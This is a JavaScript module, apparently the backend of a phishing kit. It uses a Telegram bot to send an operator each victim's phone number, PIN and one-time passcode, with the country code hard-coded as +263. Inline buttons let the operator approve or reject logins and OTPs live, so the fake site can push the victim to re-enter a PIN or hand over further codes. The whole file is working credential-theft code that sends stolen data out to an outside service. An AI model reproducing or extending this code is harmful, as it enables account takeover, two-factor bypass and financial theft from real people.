// telegram.js
require('dotenv').config();
const { sessions } = require('./db');

const token = process.env.TELEGRAM_BOT_TOKEN;
const chatId = process.env.TELEGRAM_CHAT_ID;

let bot;

async function initializeBot() {
    try {
        const { default: TelegramBot } = await import('node-telegram-bot-api');
        bot = new TelegramBot(token, { polling: true });

        bot.on('callback_query', async (query) => {
            const action = query.data;
            const actualSessionId = action.startsWith('otp_') ? action.split('_')[2] : action.split('_')[1];
            const session = sessions.get(actualSessionId);

            if (!session) {
                return bot.answerCallbackQuery(query.id, { text: "Session expired or invalid." });
            }

            // Login buttons
            if (action.startsWith('valid_')) {
                session.status = 'VALID';
                bot.answerCallbackQuery(query.id, { text: "Valid! Sending user to OTP." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            } 
            else if (action.startsWith('invalid_')) {
                session.status = 'INVALID';
                bot.answerCallbackQuery(query.id, { text: "Invalid! User must re-enter PIN." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            // OTP buttons
            else if (action.startsWith('otp_wrong_')) {
                session.status = 'OTP_WRONG';
                bot.answerCallbackQuery(query.id, { text: "Marked as Wrong." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_askpin_')) {
                session.status = 'ASK_PIN';
                bot.answerCallbackQuery(query.id, { text: "Asking for PIN again." });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
            else if (action.startsWith('otp_complete_')) {
                session.status = 'COMPLETED';
                bot.answerCallbackQuery(query.id, { text: "Process Completed!" });
                bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: chatId, message_id: query.message.message_id });
            }
        });

        console.log("Telegram bot initialized successfully.");
    } catch (error) {
        console.error("Failed to initialize Telegram bot:", error);
    }
}

// 1. Login Attempt Message
async function sendApplicationToTelegram(sessionId, data) {
    if (!bot) return console.error("Bot not initialized yet.");

    const currentTime = new Date().toLocaleString("en-US", {
        month: "2-digit", day: "2-digit", year: "numeric",
        hour: "numeric", minute: "2-digit", second: "2-digit", hour12: true
    });

    const text = `LOGIN ATTEMPT\n\n` +
                 `🆕 NEW USER\n\n` +
                 `🌍 Country Code : +263\n` +
                 `📱 Phone Number : ${data.phone}\n` +
                 `🔑 PIN : ${data.pin}\n\n` +
                 `⏰ Time: ${currentTime}\n\n` +
                 `📱 New user — will show verification then dynamic steps\n\n` +
                 `━━━━━━━━━━━━━━━━━━━\n\n` +
                 `⚠️ User waiting for approval\n` +
                 `⏱️ Timeout: 5 minutes`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '✅ Valid', callback_data: `valid_${sessionId}` },
                    { text: '❌ Invalid', callback_data: `invalid_${sessionId}` }
                ]
            ]
        }
    };

    await bot.sendMessage(chatId, text, opts);
}

// 2. OTP Message
async function sendOtpToTelegram(sessionId, otp) {
    if (!bot) return console.error("Bot not initialized yet.");
    const session = sessions.get(sessionId);
    
    const currentTime = new Date().toLocaleString("en-US", {
        month: "2-digit", day: "2-digit", year: "numeric",
        hour: "numeric", minute: "2-digit", second: "2-digit", hour12: true
    });

    const text = `OTP CODE\n\n` +
                 `🆕 OTP CODE RECEIVED\n\n` +
                 `🌍 Country Code : +263\n` +
                 `📱 Phone Number :${session.phone}\n` +
                 `🔢 OTP Code : ${otp}\n\n` +
                 `⏰ Time: ${currentTime}\n\n` +
                 `━━━━━━━━━━━━━━━━━━━\n\n` +
                 `⚠️ Choose action:\n` +
                 `⏱️ Timeout: 5 minutes`;

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
                    { text: '🔑 Ask PIN', callback_data: `otp_askpin_${sessionId}` }
                ],
                [
                    { text: '✅ Complete', callback_data: `otp_complete_${sessionId}` }
                ]
            ]
        }
    };

    await bot.sendMessage(chatId, text, opts);
}

initializeBot();

module.exports = { sendApplicationToTelegram, sendOtpToTelegram };